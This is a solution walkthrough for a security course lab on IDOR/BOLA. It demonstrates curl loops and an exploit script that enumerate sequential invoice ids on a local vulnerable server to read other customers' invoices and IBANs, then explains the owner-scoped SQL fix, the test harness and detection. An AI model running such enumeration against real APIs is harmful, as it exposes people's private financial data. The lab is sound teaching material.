# Solution — Lab 09.2 IDOR / BOLA: reading other customers' invoices

> **Spoiler warning.** This is the full answer. Try the hint in [LAB.md](LAB.md) first; come back here if you're stuck.
> **Time to follow along:** 20–30 minutes.
> **Where to run it:** any terminal with Python 3 and `curl` (Linux, macOS, or `make lab-shell`). All commands run from the lab directory:
> `cd modules/09-authn-authz/labs/idor-invoices` (relative to the repo root). No third-party packages are needed.

---

## 1. The bug in one paragraph

`vulnerable/server.py` has a `GET /invoices/<id>` handler that checks *who you are* (it requires a valid bearer token) but never checks *whether the invoice is yours*. The query on line 69 is:

```python
row = DB.execute("SELECT id, customer, amount, iban FROM invoices WHERE id = ?",   # BUG: no owner check
                 (int(m.group(1)),)).fetchone()
```

The only input is the id from the URL. Any logged-in user can supply any id, ids are sequential (1001, 1002, 1003 ...), so alice can walk the id space and read bob's invoices, including his IBAN. This is **Broken Object Level Authorization (BOLA)**, also called **IDOR** (Insecure Direct Object Reference), number 1 in the OWASP API Security Top 10.

## 2. Background you need

- **Authentication** answers "who is calling?" (here: the bearer token maps to `alice`).
- **Authorization** answers "may *this* caller do *this action* on *this object*?" There are three levels (see the module README, [section 8](../../README.md#8-broken-object--function--and-property-level-authorization)):
  - *object level* (BOLA, this lab): may alice read invoice 1003?
  - *function level* (BFLA): may alice call `DELETE /users/42` at all?
  - *property level* (BOPLA / mass assignment, Lab 09.4): may alice set `is_admin`?
- The list endpoint `GET /invoices` *is* scoped (`WHERE owner = ?`), which is why the UI looks correct. The bug only shows when you call the detail endpoint directly with an id you weren't shown. "The UI only shows your own ids" is not an authorization check.

```
   alice's browser                      server                            SQLite
   ---------------                      ------                            ------
   GET /invoices/1003  ──Bearer tok──►  caller() -> "alice"   (authn OK)
                                        SELECT ... WHERE id = 1003  ───►  row owned by bob
                                        ◄──────────────────────────────── (1003, Bob GmbH, ...)
   ◄── 200 {bob's invoice} ───────────  (no "is this alice's?" step)
```

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable server

```bash
# dir: modules/09-authn-authz/labs/idor-invoices
python3 vulnerable/server.py 19092 &
PID=$!
```

There is no output; the server logs nothing (`log_message` is overridden). It listens on `127.0.0.1:19092` only.

### Step 2 — Log in as alice and look at the token

```bash
curl -s localhost:19092/login -d '{"user":"alice","password":"alice-pw"}'
```

Real output (your token will differ, it is random):

```
{"token": "htuIQ05BlyPSONNX-wzZUA"}
```

**What it means:** the server generated a random token with `secrets.token_urlsafe(16)` and stored `TOKENS[token] = "alice"` in memory. Every later request presents this token in `Authorization: Bearer ...`, and `caller()` looks it up. Save it in a shell variable:

```bash
TOK=$(curl -s localhost:19092/login -d '{"user":"alice","password":"alice-pw"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
echo "$TOK"
```

### Step 3 — List your own invoices (LAB step 1)

```bash
curl -s localhost:19092/invoices -H "Authorization: Bearer $TOK"
```

```
[{"id": 1001, "customer": "Alice Ltd", "amount": 120.0, "iban": "DE89 3704 0044 0532 0130 00"}, {"id": 1002, "customer": "Alice Ltd", "amount": 75.5, "iban": "DE89 3704 0044 0532 0130 00"}]
```

**What it means:** alice owns 1001 and 1002. The ids are small, sequential integers, so the neighbours (1000, 1003, ...) are obvious guesses. This list is correctly filtered by owner, so the app looks safe from the UI.

### Step 4 — Request somebody else's invoice

```bash
curl -s -i localhost:19092/invoices/1003 -H "Authorization: Bearer $TOK"
```

```
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.13.18
Date: Wed, 23 Dec 2026 20:20:30 GMT
Content-Type: application/json
Content-Length: 99

{"id": 1003, "customer": "Bob GmbH", "amount": 9800.0, "iban": "FR14 2004 1010 0505 0001 3M02 606"}
```

**What it means:** alice just read bob's €9,800 invoice and his bank account number. The server authenticated her and then fetched the row by id alone.

For comparison, the same request without a token is rejected, which proves the *authentication* part works:

```bash
curl -s -i localhost:19092/invoices/1003
```

```
HTTP/1.0 401 Unauthorized
...
{"error": "login required"}
```

### Step 5 — Enumerate the neighbourhood (LAB step 2)

```bash
for i in 999 1000 1001 1002 1003 1004 1005; do
  printf "%s " $i
  curl -s -o /dev/null -w "%{http_code}\n" localhost:19092/invoices/$i -H "Authorization: Bearer $TOK"
done
```

```
999 404
1000 404
1001 200
1002 200
1003 200
1004 200
1005 404
```

**What it means:** every id that exists returns 200, whoever owns it. 404 means "no such row". If the server had returned **403** for "exists but not yours", that would still leak information: the attacker learns which ids exist (an *existence oracle*), which tells them how many customers you have and which ids to target with other bugs. The patch returns the same 404 for both cases.

### Step 6 — Run the provided exploit

```bash
python3 exploit/exploit.py 19092; echo "exit code: $?"
```

```
[*] alice's own invoices: [1001, 1002]
[+] /invoices/1003 -> {'id': 1003, 'customer': 'Bob GmbH', 'amount': 9800.0, 'iban': 'FR14 2004 1010 0505 0001 3M02 606'}
[+] /invoices/1004 -> {'id': 1004, 'customer': 'Bob GmbH', 'amount': 410.0, 'iban': 'FR14 2004 1010 0505 0001 3M02 606'}
EXPLOIT SUCCEEDED: read 2 invoices belonging to other users
exit code: 0
```

Stop the vulnerable server before going on:

```bash
kill $PID
```

### Step 7 — Start the patched server and repeat

```bash
python3 patched/server.py 19092 &
PID=$!
TOK=$(curl -s localhost:19092/login -d '{"user":"alice","password":"alice-pw"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
for i in 1001 1003 1005; do
  printf "%s " $i
  curl -s -w " %{http_code}\n" localhost:19092/invoices/$i -H "Authorization: Bearer $TOK"
done
```

```
1001 {"id": 1001, "customer": "Alice Ltd", "amount": 120.0, "iban": "DE89 3704 0044 0532 0130 00"} 200
1003 {"error": "not found"} 404
1005 {"error": "not found"} 404
```

**What it means:** alice still reads her own invoice. Bob's invoice (1003, exists) and a non-existent invoice (1005) now produce **byte-for-byte identical** responses, so there's nothing to enumerate.

```bash
python3 exploit/exploit.py 19092; echo "exit code: $?"
python3 exploit/exploit.py 19092 --legit; echo "exit code: $?"
kill $PID
```

```
[*] alice's own invoices: [1001, 1002]
EXPLOIT FAILED: only our own invoices are reachable
exit code: 1
[*] alice's own invoices: [1001, 1002]
own invoices readable: True
exit code: 0
```

`--legit` is the functional check: the fix must not break the normal use case.

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
_, t = call(port, "/login", body={"user": "alice", "password": "alice-pw"})
tok = t["token"]
```
Log in as a normal, legitimate user. BOLA never needs stolen credentials; any account will do, including one the attacker signed up for.

```python
_, mine = call(port, "/invoices", tok)
my_ids = {i["id"] for i in mine}
```
Learn the id format from our own data. This is how real attackers start: look at your own objects, then guess the neighbours.

```python
for i in range(min(my_ids) - 5, max(my_ids) + 10):
    if i in my_ids:
        continue
    st, inv = call(port, f"/invoices/{i}", tok)
    if st == 200:
        stolen.append(inv)
```
Walk ids 996..1011, skipping our own. Anything that returns 200 belongs to someone else, so it's a leak. Against the vulnerable server 1003 and 1004 come back; against the patched server every foreign id is 404.

```python
if stolen:
    print(f"EXPLOIT SUCCEEDED: ...")
    sys.exit(0)
print("EXPLOIT FAILED: ...")
sys.exit(1)
```
The book's exit-code convention: 0 = attack worked, 1 = attack blocked. `test.sh` relies on it.

## 5. The fix, explained

```diff
-            row = DB.execute("SELECT id, customer, amount, iban FROM invoices WHERE id = ?",   # BUG: no owner check
-                             (int(m.group(1)),)).fetchone()
+            row = DB.execute("SELECT id, customer, amount, iban FROM invoices WHERE id = ? AND owner = ?",
+                             (int(m.group(1)), user)).fetchone()
             if not row:
                 return self.send(404, {"error": "not found"})
```

That's the whole change (plus the docstring). Why it works:

1. **The ownership predicate lives in the data access itself.** `user` comes from the server-side token lookup, never from the request body or URL. There is no moment where bob's row is loaded into memory and then "checked", so a forgotten `if` cannot leak it. Anyone who copies this query into a new handler copies the check too.
2. **One response for "missing" and "not yours".** When the row isn't alice's, the query returns nothing, so the existing `if not row: return 404` path handles it. No 403, no different message, no timing gap from a second query.
3. **Parameterized query.** `?` placeholders keep this safe from SQL injection too; never build the `owner` clause with string formatting.

**What it still does NOT cover:**
- Other verbs and endpoints on the same object (`PUT`, `DELETE`, `/invoices/1003/pdf`, exports). Each needs the same check, ideally through one shared function such as `get_invoice_for(user, id)`.
- Nested resources: `/customers/1/invoices/1003` must check the *leaf* (the invoice), not only that you can see customer 1.
- Batch endpoints like `/invoices?ids=1,2,3` and GraphQL arguments.
- Shared access (accountants, teammates): a plain `owner = ?` is too simple; you need a policy function or relationship-based model (README section 7.3).
- Switching to UUIDs would **not** have fixed the bug; it only makes guessing slower. Ids leak via emails, `Referer` headers, logs and other API responses.

## 6. Verify

```bash
# dir: modules/09-authn-authz/labs/idor-invoices
bash test.sh
```

Real output:

```
== exploit vs vulnerable ==
[*] alice's own invoices: [1001, 1002]
[+] /invoices/1003 -> {'id': 1003, 'customer': 'Bob GmbH', 'amount': 9800.0, 'iban': 'FR14 2004 1010 0505 0001 3M02 606'}
[+] /invoices/1004 -> {'id': 1004, 'customer': 'Bob GmbH', 'amount': 410.0, 'iban': 'FR14 2004 1010 0505 0001 3M02 606'}
EXPLOIT SUCCEEDED: read 2 invoices belonging to other users
== exploit vs patched ==
[*] alice's own invoices: [1001, 1002]
EXPLOIT FAILED: only our own invoices are reachable
== functional check vs patched ==
[*] alice's own invoices: [1001, 1002]
own invoices readable: True
PASS: exploit succeeds on vulnerable, fails on patched
```

`test.sh` starts each server on port 19092, runs the exploit, kills the server, and passes only if vulnerable = exploited, patched = blocked, and the legit check succeeds.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `OSError: [Errno 98] Address already in use` | A server from an earlier step is still on port 19092. | `kill $PID`, or find it with `ps aux \| grep server.py` (macOS/Linux: `lsof -i :19092`) and kill that PID. |
| `test.sh` says `patched=0 (want 1)` even though you didn't touch the code | A *vulnerable* server you started by hand is still running on 19092; the patched one failed to bind and the exploit hit the old process. | Kill every stray `server.py` on 19092, then rerun `bash test.sh`. |
| `{"error": "login required"}` on every request | `$TOK` is empty (login failed or you opened a new shell). | Rerun the `TOK=$(...)` line and `echo "$TOK"`. |
| `KeyError: 'token'` from the `python3 -c` one-liner | Wrong password or JSON quoting; the response was `{"error": "bad credentials"}`. | Use exactly `'{"user":"alice","password":"alice-pw"}'` with single quotes around it. |
| `curl: (7) Failed to connect` | Server not started yet, or it crashed. | Wait a moment after `&`; run it in the foreground to see errors. |
| Your own patch makes `--legit` fail | You used the wrong variable (for example the URL id) as the owner, or swapped the parameter order. | Parameters must be `(invoice_id, user)` to match `id = ? AND owner = ?`. |

## 8. Check your understanding

1. Why is returning `403 Forbidden` for "exists but not yours" worse than `404`?
<details><summary>Answer</summary>
403 confirms the object exists. An attacker can map which ids are live, estimate your customer count, and target those ids with other bugs. Returning the same 404 (same body, same timing) for missing and not-yours removes that oracle.
</details>

2. A teammate proposes switching invoice ids to random UUIDv4 instead of adding the owner check. What do you say?
<details><summary>Answer</summary>
UUIDs only make blind guessing slow; they are not secrets. Ids leak through shared links in email, the `Referer` header, server and proxy logs, browser history, and other API responses (for example, a "recent activity" feed). Once an attacker has one, the missing check still lets them read it. Use UUIDs if you like, but keep the authorization check.
</details>

3. Why put the check in the SQL `WHERE` clause rather than loading the row and then doing `if row.owner != user: return 404`?
<details><summary>Answer</summary>
Both are correct if written carefully, but in the query form there is no code path where another user's object is in memory unchecked, so later edits (an extra log line, an early return, a new handler that reuses the load) can't leak it. It also makes the check travel with the query when the code is copied. At scale you push this further into a scoped repository, ORM manager, or database row-level security.
</details>

4. The patched server adds `PATCH /invoices/<id>` next month. What must be true of it?
<details><summary>Answer</summary>
It needs the same object-level check, for the `update` action, on the invoice being changed. The safest design is a single function (`load_invoice_for(user, id, action)`) that every handler must call, plus per-route tests like "alice cannot PATCH bob's invoice".
</details>

5. What log signal would have caught this attack in production before the fix?
<details><summary>Answer</summary>
One principal requesting many distinct invoice ids in a short window, especially sequential ones, with a mix of 200s and 404s. After the fix, log `(subject, object, owner, decision)` and alert on any successful read where `owner != subject`, which should never happen.
</details>
